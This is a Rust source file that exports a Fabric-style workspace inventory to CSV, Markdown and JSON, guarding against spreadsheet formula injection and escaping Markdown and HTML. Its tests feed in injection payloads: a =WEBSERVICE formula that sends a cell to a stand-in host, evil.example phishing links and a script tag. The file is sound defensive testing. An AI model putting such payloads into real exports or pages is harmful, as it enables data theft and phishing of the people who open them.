//! Inventory export (FST-002): CSV, Markdown and JSON with scope and
//! completeness stated, so a partial listing is never mistaken for the tenant.

use serde_json::{Value, json};

use crate::model::{
    Environment, FactSource, Inventory, Item, LabelSource, ListingFailure, Workspace,
};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ExportFormat {
    Csv,
    Markdown,
    Json,
}

impl ExportFormat {
    pub fn extension(self) -> &'static str {
        match self {
            Self::Csv => "csv",
            Self::Markdown => "md",
            Self::Json => "json",
        }
    }
}

/// Columns: workspace_id, workspace_name, environment, item_id, item_type,
/// item_name, description. CSV is RFC 4180 (quote when needed, `""` escape,
/// CRLF line ends), neutralizes spreadsheet formulas (see [`csv_field`]) and
/// always opens with a one-cell `#` scope line (complete/partial,
/// observed-at, source). Markdown has a scope line (complete/partial,
/// observed-at, source, failed workspaces) then a table per workspace with
/// Markdown syntax escaped. JSON is an object `{observedAt, source,
/// complete, failedWorkspaces, workspaces:[{…, items:[…]}]}`.
pub fn export_inventory(inventory: &Inventory, format: ExportFormat) -> String {
    match format {
        ExportFormat::Csv => to_csv(inventory),
        ExportFormat::Markdown => to_markdown(inventory),
        ExportFormat::Json => to_json(inventory),
    }
}

/// Partial when pagination stopped early or any workspace listing failed.
pub fn is_partial(inventory: &Inventory) -> bool {
    !inventory.complete || !inventory.failed_workspaces.is_empty()
}

struct Group<'a> {
    id: &'a str,
    workspace: Option<&'a Workspace>,
    items: Vec<&'a Item>,
}

/// Workspaces in listing order, then items whose workspace is not listed.
fn groups(inventory: &Inventory) -> Vec<Group<'_>> {
    let mut out: Vec<Group<'_>> = inventory
        .workspaces
        .iter()
        .map(|w| Group {
            id: &w.id,
            workspace: Some(w),
            items: inventory.items_in(&w.id).collect(),
        })
        .collect();
    for item in &inventory.items {
        let ws = item.key.workspace_id.as_str();
        if inventory.workspace(ws).is_some() {
            continue;
        }
        match out.iter_mut().find(|g| g.workspace.is_none() && g.id == ws) {
            Some(g) => g.items.push(item),
            None => out.push(Group {
                id: ws,
                workspace: None,
                items: vec![item],
            }),
        }
    }
    out
}

fn env_name(env: Environment) -> &'static str {
    match env {
        Environment::Dev => "Dev",
        Environment::Test => "Test",
        Environment::Prod => "Prod",
    }
}

/// The word an export uses for where its facts came from. Written out so
/// that renaming a variant cannot change a file format.
pub(crate) fn source_word(source: FactSource) -> &'static str {
    match source {
        FactSource::FabricRest => "FabricRest",
        FactSource::SqlEndpoint => "SqlEndpoint",
        FactSource::DeltaLog => "DeltaLog",
        FactSource::OneLake => "OneLake",
        FactSource::SampleData => "SampleData",
    }
}

/// The word an export uses for why a read failed; stable like
/// [`source_word`].
pub(crate) fn failure_kind_word(kind: ListingFailure) -> &'static str {
    match kind {
        ListingFailure::NoAccess => "NoAccess",
        ListingFailure::SignInExpired => "SignInExpired",
        ListingFailure::NotFound => "NotFound",
        ListingFailure::Throttled => "Throttled",
        ListingFailure::Other => "Other",
    }
}

fn source_name(inventory: &Inventory) -> &'static str {
    source_word(inventory.source)
}

fn observed(inventory: &Inventory) -> String {
    inventory
        .observed_at
        .to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

pub(crate) fn single_line(s: &str) -> String {
    s.replace("\r\n", " ").replace(['\r', '\n'], " ")
}

/// One RFC 4180 field. A value a spreadsheet would run as a formula gets a
/// `'` prefix: one whose first character after any leading whitespace or
/// control characters is `= + - @`, or one that starts with a tab or a
/// carriage return. A field holding a comma, quote, line break or tab is
/// quoted (a tab starts a new cell when CSV text is pasted into a sheet).
pub(crate) fn csv_field(raw: &str) -> String {
    let first = raw
        .trim_start_matches(|c: char| c.is_whitespace() || c.is_control())
        .chars()
        .next();
    let formula = matches!(first, Some('=' | '+' | '-' | '@')) || raw.starts_with(['\t', '\r']);
    let guarded = if formula {
        format!("'{raw}")
    } else {
        raw.to_string()
    };
    if guarded.contains([',', '"', '\r', '\n', '\t']) {
        format!("\"{}\"", guarded.replace('"', "\"\""))
    } else {
        guarded
    }
}

/// A `#` notice line that is one CSV cell, whatever `text` holds: a name in
/// it cannot end the cell and start a formula in the next one.
pub(crate) fn csv_notice(text: &str) -> String {
    format!("{}\r\n", csv_field(&format!("# {}", single_line(text))))
}

fn to_csv(inventory: &Inventory) -> String {
    // Scope line first, so a partial or sample file is never mistaken for
    // the tenant.
    let mut out = if is_partial(inventory) {
        csv_notice(&format!(
            "PARTIAL inventory observed {}; source {}; {} workspace(s) failed{}",
            observed(inventory),
            source_name(inventory),
            inventory.failed_workspaces.len(),
            if inventory.complete {
                ""
            } else {
                "; listing stopped early"
            }
        ))
    } else {
        csv_notice(&format!(
            "Complete inventory observed {}; source {}",
            observed(inventory),
            source_name(inventory)
        ))
    };
    out.push_str(
        "workspace_id,workspace_name,environment,item_id,item_type,item_name,description\r\n",
    );
    for g in groups(inventory) {
        let ws_name = g.workspace.map(|w| w.display_name.as_str()).unwrap_or("");
        let env = g
            .workspace
            .and_then(|w| w.environment)
            .map(|l| env_name(l.environment))
            .unwrap_or("");
        for item in g.items {
            let fields = [
                g.id,
                ws_name,
                env,
                &item.key.item_id,
                item.item_type.api_name(),
                &item.display_name,
                item.description.as_deref().unwrap_or(""),
            ];
            let line: Vec<String> = fields.iter().map(|f| csv_field(f)).collect();
            out.push_str(&line.join(","));
            out.push_str("\r\n");
        }
    }
    out
}

/// One line of Markdown text with its syntax escaped: table pipes, links and
/// images (`[` `]`), raw HTML (`<` `>` `&`), emphasis (`*` `_` `~`) and code
/// spans. A name or description is shown as written, never as a link, an
/// image or markup.
pub(crate) fn md_cell(s: &str) -> String {
    let line = single_line(s);
    let mut out = String::with_capacity(line.len());
    for c in line.chars() {
        match c {
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '&' => out.push_str("&amp;"),
            '\\' | '|' | '[' | ']' | '*' | '_' | '~' | '`' => {
                out.push('\\');
                out.push(c);
            }
            _ => out.push(c),
        }
    }
    out
}

fn to_markdown(inventory: &Inventory) -> String {
    let mut out = String::from("# Fabric inventory\n\n");
    let scope = if is_partial(inventory) {
        "**Partial** inventory"
    } else {
        "Complete inventory"
    };
    out.push_str(&format!(
        "{scope} · observed {} · source {}",
        observed(inventory),
        source_name(inventory)
    ));
    if !inventory.complete {
        out.push_str(" · listing stopped early");
    }
    if inventory.failed_workspaces.is_empty() {
        out.push_str(" · failed workspaces: none");
    } else {
        let failed: Vec<String> = inventory
            .failed_workspaces
            .iter()
            .map(|f| {
                format!(
                    "{} [{}] ({})",
                    md_cell(&f.name),
                    md_cell(&f.id),
                    md_cell(&f.reason)
                )
            })
            .collect();
        out.push_str(&format!(" · failed workspaces: {}", failed.join(", ")));
    }
    out.push('\n');
    for g in groups(inventory) {
        let title = g.workspace.map(|w| w.display_name.as_str()).unwrap_or(g.id);
        out.push_str(&format!("\n## {}\n\n", md_cell(title)));
        let env = g
            .workspace
            .and_then(|w| w.environment)
            .map(|l| env_name(l.environment));
        out.push_str(&format!(
            "Workspace id `{}`",
            single_line(g.id).replace('`', "")
        ));
        if let Some(env) = env {
            out.push_str(&format!(" · environment {env}"));
        }
        out.push_str("\n\n");
        if g.items.is_empty() {
            out.push_str("_No items._\n");
            continue;
        }
        out.push_str("| Name | Type | Item id | Description |\n| --- | --- | --- | --- |\n");
        for item in g.items {
            out.push_str(&format!(
                "| {} | {} | {} | {} |\n",
                md_cell(&item.display_name),
                md_cell(item.item_type.api_name()),
                md_cell(&item.key.item_id),
                md_cell(item.description.as_deref().unwrap_or(""))
            ));
        }
    }
    out
}

fn to_json(inventory: &Inventory) -> String {
    let workspaces: Vec<Value> = groups(inventory)
        .into_iter()
        .map(|g| {
            let items: Vec<Value> = g
                .items
                .iter()
                .map(|i| {
                    json!({
                        "id": i.key.item_id,
                        "type": i.item_type.api_name(),
                        "displayName": i.display_name,
                        "description": i.description,
                        "folderId": i.folder_id,
                    })
                })
                .collect();
            let w = g.workspace;
            json!({
                "id": g.id,
                "displayName": w.map(|w| w.display_name.clone()),
                "description": w.and_then(|w| w.description.clone()),
                "capacityId": w.and_then(|w| w.capacity_id.clone()),
                "environment": w.and_then(|w| w.environment).map(|l| env_name(l.environment)),
                "environmentSource": w.and_then(|w| w.environment).map(|l| match l.source {
                    LabelSource::User => "user",
                    LabelSource::WorkspaceName => "workspaceName",
                    LabelSource::DeploymentStage => "deploymentPipelineStage",
                }),
                "items": items,
            })
        })
        .collect();
    let failed: Vec<Value> = inventory
        .failed_workspaces
        .iter()
        .map(|f| json!({ "workspaceId": f.id, "workspaceName": f.name, "reason": f.reason }))
        .collect();
    let doc = json!({
        "observedAt": observed(inventory),
        "source": source_name(inventory),
        "complete": !is_partial(inventory),
        "failedWorkspaces": failed,
        "workspaces": workspaces,
    });
    serde_json::to_string_pretty(&doc).unwrap_or_default()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{EnvironmentLabel, FactSource, FailedWorkspace, ItemType, ResourceKey};
    use chrono::{TimeZone, Utc};

    fn item(ws: &str, id: &str, ty: ItemType, name: &str, desc: Option<&str>) -> Item {
        Item {
            key: ResourceKey {
                workspace_id: ws.into(),
                item_id: id.into(),
            },
            item_type: ty,
            display_name: name.into(),
            description: desc.map(Into::into),
            folder_id: None,
        }
    }

    fn inventory(complete: bool, failed: &[(&str, &str)]) -> Inventory {
        Inventory {
            workspaces: vec![
                Workspace {
                    id: "ws-1".into(),
                    display_name: "Sales | Prod".into(),
                    description: None,
                    capacity_id: Some("cap-1".into()),
                    environment: Some(EnvironmentLabel {
                        environment: Environment::Prod,
                        source: LabelSource::WorkspaceName,
                    }),
                },
                Workspace {
                    id: "ws-2".into(),
                    display_name: "Empty".into(),
                    description: None,
                    capacity_id: None,
                    environment: None,
                },
            ],
            items: vec![
                item(
                    "ws-1",
                    "it-1",
                    ItemType::Lakehouse,
                    "Lake, \"main\"",
                    Some("=HYPERLINK(\"x\")"),
                ),
                item(
                    "ws-1",
                    "it-2",
                    ItemType::Notebook,
                    "a|b",
                    Some("line1\nline2"),
                ),
                item(
                    "ws-9",
                    "it-3",
                    ItemType::Other("Reflex".into()),
                    "@orphan",
                    None,
                ),
            ],
            failed_workspaces: failed
                .iter()
                .map(|(id, reason)| FailedWorkspace {
                    id: (*id).into(),
                    name: format!("{id} name"),
                    reason: (*reason).into(),
                    kind: Default::default(),
                    code: None,
                    request_id: None,
                })
                .collect(),
            complete,
            source: FactSource::FabricRest,
            observed_at: Utc.with_ymd_and_hms(2026, 5, 6, 7, 8, 9).unwrap(),
        }
    }

    #[test]
    fn extensions() {
        assert_eq!(ExportFormat::Csv.extension(), "csv");
        assert_eq!(ExportFormat::Markdown.extension(), "md");
        assert_eq!(ExportFormat::Json.extension(), "json");
    }

    #[test]
    fn csv_quotes_guards_formulas_and_uses_crlf() {
        let csv = export_inventory(&inventory(true, &[]), ExportFormat::Csv);
        let expected = "# Complete inventory observed 2026-05-06T07:08:09Z; source FabricRest\r\n\
workspace_id,workspace_name,environment,item_id,item_type,item_name,description\r\n\
ws-1,Sales | Prod,Prod,it-1,Lakehouse,\"Lake, \"\"main\"\"\",\"'=HYPERLINK(\"\"x\"\")\"\r\n\
ws-1,Sales | Prod,Prod,it-2,Notebook,a|b,\"line1\nline2\"\r\n\
ws-9,,,it-3,Reflex,'@orphan,\r\n";
        assert_eq!(csv, expected);
    }

    #[test]
    fn csv_field_guard_covers_each_trigger() {
        assert_eq!(csv_field("+1"), "'+1");
        assert_eq!(csv_field("-1"), "'-1");
        assert_eq!(csv_field("@a"), "'@a");
        assert_eq!(csv_field("=a,b"), "\"'=a,b\"");
        assert_eq!(csv_field("a=b"), "a=b");
        assert_eq!(csv_field("cr\rhere"), "\"cr\rhere\"");
        assert_eq!(csv_field(""), "");
    }

    #[test]
    fn csv_field_guards_formulas_behind_whitespace_and_quotes_tabs() {
        for (raw, expected) in [
            (" =1+1", "' =1+1"),
            ("\u{a0}@SUM(A1)", "'\u{a0}@SUM(A1)"),
            ("\t=1+1", "\"'\t=1+1\""),
            ("\r-2", "\"'\r-2\""),
            ("\n+3", "\"'\n+3\""),
            ("\u{1}=cmd", "'\u{1}=cmd"),
            ("\tplain", "\"'\tplain\""),
            ("a\t=1+1", "\"a\t=1+1\""),
            (" plain", " plain"),
            ("a - b", "a - b"),
        ] {
            assert_eq!(csv_field(raw), expected, "{raw:?}");
        }
    }

    #[test]
    fn csv_notice_is_one_cell_whatever_it_holds() {
        assert_eq!(csv_notice("plain; text"), "# plain; text\r\n");
        assert_eq!(
            csv_notice("refused: Ops,=WEBSERVICE(\"http://x/\"&B3),\nnext"),
            "\"# refused: Ops,=WEBSERVICE(\"\"http://x/\"\"&B3), next\"\r\n"
        );
    }

    #[test]
    fn every_csv_names_its_source_and_time() {
        let mut inv = inventory(true, &[]);
        inv.source = FactSource::SampleData;
        let csv = export_inventory(&inv, ExportFormat::Csv);
        let mut lines = csv.split("\r\n");
        assert_eq!(
            lines.next().unwrap(),
            "# Complete inventory observed 2026-05-06T07:08:09Z; source SampleData"
        );
        assert!(lines.next().unwrap().starts_with("workspace_id,"));
        let partial = export_inventory(&inventory(false, &[("ws-x", "403")]), ExportFormat::Csv);
        assert!(
            partial
                .split("\r\n")
                .next()
                .unwrap()
                .contains("observed 2026-05-06T07:08:09Z; source FabricRest;")
        );
    }

    #[test]
    fn exported_words_are_fixed() {
        let sources = [
            (FactSource::FabricRest, "FabricRest"),
            (FactSource::SqlEndpoint, "SqlEndpoint"),
            (FactSource::DeltaLog, "DeltaLog"),
            (FactSource::OneLake, "OneLake"),
            (FactSource::SampleData, "SampleData"),
        ];
        for (source, word) in sources {
            assert_eq!(source_word(source), word);
        }
        let kinds = [
            (ListingFailure::NoAccess, "NoAccess"),
            (ListingFailure::SignInExpired, "SignInExpired"),
            (ListingFailure::NotFound, "NotFound"),
            (ListingFailure::Throttled, "Throttled"),
            (ListingFailure::Other, "Other"),
        ];
        for (kind, word) in kinds {
            assert_eq!(failure_kind_word(kind), word);
        }
    }

    #[test]
    fn markdown_escapes_links_images_html_emphasis_and_code() {
        for (raw, expected) in [
            (
                "[Re-authenticate](https://evil.example)",
                r"\[Re-authenticate\](https://evil.example)",
            ),
            (
                "![x](https://evil.example/t.png)",
                r"!\[x\](https://evil.example/t.png)",
            ),
            (
                "<img src=\"https://evil.example/t\">",
                "&lt;img src=\"https://evil.example/t\"&gt;",
            ),
            ("a & b &lt;", "a &amp; b &amp;lt;"),
            ("*bold* _em_ ~~gone~~", r"\*bold\* \_em\_ \~\~gone\~\~"),
            ("`code`", r"\`code\`"),
            ("plain name 1.2-3", "plain name 1.2-3"),
        ] {
            assert_eq!(md_cell(raw), expected, "{raw}");
        }
        let mut inv = inventory(true, &[]);
        inv.items[0].display_name = "[Sign in](https://evil.example)".into();
        inv.items[0].description = Some("<script>alert(1)</script>".into());
        let md = export_inventory(&inv, ExportFormat::Markdown);
        assert!(
            !md.contains("[Sign in](") && !md.contains("<script>"),
            "{md}"
        );
        assert!(md.contains(r"\[Sign in\](https://evil.example)"));
    }

    #[test]
    fn partial_csv_says_so_before_header() {
        let csv = export_inventory(&inventory(false, &[("ws-x", "403")]), ExportFormat::Csv);
        let first = csv.split("\r\n").next().unwrap();
        assert!(first.starts_with("# PARTIAL inventory"), "{first}");
        assert!(first.contains("1 workspace(s) failed") && first.contains("stopped early"));
        assert!(
            csv.split("\r\n")
                .nth(1)
                .unwrap()
                .starts_with("workspace_id,")
        );
        let complete = export_inventory(&inventory(true, &[]), ExportFormat::Csv);
        assert!(complete.starts_with("# Complete inventory observed "));
    }

    #[test]
    fn markdown_has_scope_line_and_escaped_tables() {
        let md =
            export_inventory(&inventory(true, &[]), ExportFormat::Markdown).replace("\r\n", "\n");
        let lines: Vec<&str> = md.lines().collect();
        assert_eq!(
            lines[2],
            "Complete inventory · observed 2026-05-06T07:08:09Z · source FabricRest · failed workspaces: none"
        );
        assert!(md.contains("## Sales \\| Prod\n"));
        assert!(md.contains("Workspace id `ws-1` · environment Prod"));
        assert!(md.contains(r"| a\|b | Notebook | it-2 | line1 line2 |"));
        assert!(md.contains("## Empty\n\nWorkspace id `ws-2`\n\n_No items._"));
        assert!(md.contains("## ws-9\n"));
        assert_eq!(md_cell(r"a\|b"), r"a\\\|b");
    }

    #[test]
    fn markdown_partial_scope_line_names_failures() {
        let md = export_inventory(
            &inventory(false, &[("ws-x", "Forbidden | 403")]),
            ExportFormat::Markdown,
        )
        .replace("\r\n", "\n");
        let scope = md.lines().nth(2).unwrap();
        assert!(
            scope.starts_with("**Partial** inventory · observed 2026-05-06T07:08:09Z"),
            "{scope}"
        );
        assert!(scope.contains("listing stopped early"));
        assert!(scope.contains("failed workspaces: ws-x name [ws-x] (Forbidden \\| 403)"));
        // Failed workspaces alone make it partial.
        let md = export_inventory(
            &inventory(true, &[("ws-x", "boom")]),
            ExportFormat::Markdown,
        );
        assert!(md.contains("**Partial** inventory"));
        assert!(!md.contains("stopped early"));
    }

    #[test]
    fn json_round_trips_with_scope_fields() {
        let text = export_inventory(&inventory(true, &[]), ExportFormat::Json);
        let v: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(v["complete"], json!(true));
        assert_eq!(v["observedAt"], json!("2026-05-06T07:08:09Z"));
        assert_eq!(v["source"], json!("FabricRest"));
        assert_eq!(v["failedWorkspaces"], json!([]));
        let ws = v["workspaces"].as_array().unwrap();
        assert_eq!(ws.len(), 3);
        assert_eq!(ws[0]["displayName"], json!("Sales | Prod"));
        assert_eq!(ws[0]["environment"], json!("Prod"));
        assert_eq!(ws[0]["environmentSource"], json!("workspaceName"));
        assert_eq!(ws[0]["items"][0]["description"], json!("=HYPERLINK(\"x\")"));
        assert_eq!(ws[0]["items"][1]["type"], json!("Notebook"));
        assert_eq!(ws[1]["items"], json!([]));
        assert_eq!(ws[2]["id"], json!("ws-9"));
        assert_eq!(ws[2]["displayName"], Value::Null);
        assert_eq!(ws[2]["items"][0]["type"], json!("Reflex"));
    }

    #[test]
    fn json_partial_is_not_complete() {
        for inv in [inventory(false, &[]), inventory(true, &[("ws-x", "boom")])] {
            let v: Value =
                serde_json::from_str(&export_inventory(&inv, ExportFormat::Json)).unwrap();
            assert_eq!(v["complete"], json!(false));
        }
        let v: Value = serde_json::from_str(&export_inventory(
            &inventory(true, &[("ws-x", "boom")]),
            ExportFormat::Json,
        ))
        .unwrap();
        assert_eq!(
            v["failedWorkspaces"],
            json!([{ "workspaceId": "ws-x", "workspaceName": "ws-x name", "reason": "boom" }])
        );
    }
}
